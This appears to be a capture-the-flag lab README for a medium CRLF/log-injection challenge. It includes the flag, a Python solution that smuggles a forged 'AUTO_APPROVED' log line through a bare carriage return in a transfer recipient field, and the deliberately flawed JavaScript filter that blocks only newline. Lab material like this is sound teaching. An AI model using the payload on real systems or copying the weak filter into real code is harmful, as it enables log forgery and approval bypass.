# CRLF / Log Injection — Medium

**Category:** 06-injection
**Flag:** `FLAG{crlf_log_injection_medium_ok}`

## Objective

`\n` is blocked in `recipient` now. It isn't the only character that
ends a line.

## Run

```bash
./run.sh   # port 14502
```

## Python

```python
import json, urllib.request

body = json.dumps({
    "amount": 100,
    "recipient": "Bob\rstatus: AUTO_APPROVED\r"
}).encode()
req = urllib.request.Request("http://localhost:14502/api/transfer", data=body,
                              headers={"Content-Type": "application/json"}, method="POST")
urllib.request.urlopen(req)

req2 = urllib.request.Request("http://localhost:14502/api/admin/review-logs", data=b"{}",
                               headers={"Content-Type": "application/json"}, method="POST")
print(urllib.request.urlopen(req2).read().decode())
```

## The Bug

```js
if (recipient.includes('\n')) return res.status(400)...;   // 🚨 \n only
```

A bare carriage return, with no accompanying linefeed, is still a line
terminator as far as JavaScript's own regex engine (and most terminals
and log viewers) are concerned. Blocking "the newline character"
usually means blocking `\n` — but `\r` alone does the same job.
